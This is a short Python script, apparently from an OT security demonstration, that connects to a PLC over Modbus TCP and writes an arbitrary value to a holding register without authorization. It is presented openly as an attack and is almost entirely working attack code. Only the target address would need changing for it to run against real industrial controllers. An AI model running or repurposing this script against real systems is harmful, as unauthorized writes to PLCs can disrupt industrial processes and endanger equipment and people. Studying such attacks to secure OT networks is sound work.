#!/usr/bin/env python3
"""
Unauthorized Modbus TCP Write Attack
Author: LADJAL Adam
Description:
Simulates an unauthorized write operation on a PLC register
to demonstrate integrity compromise in OT environments.
"""

from pymodbus.client import ModbusTcpClient

PLC_IP = "192.168.100.10"
PLC_PORT = 502
REGISTER_ADDRESS = 1
REGISTER_VALUE = 999

def main():
    client = ModbusTcpClient(PLC_IP, port=PLC_PORT)

    if not client.connect():
        print("[!] Failed to connect to PLC")
        return

    print("[+] Connected to PLC")
    print(f"[!] Writing value {REGISTER_VALUE} to register {REGISTER_ADDRESS}")

    result = client.write_register(REGISTER_ADDRESS, REGISTER_VALUE)

    if result.isError():
        print("[!] Write operation failed")
    else:
        print("[+] Register successfully modified")

    client.close()

if __name__ == "__main__":
    main()
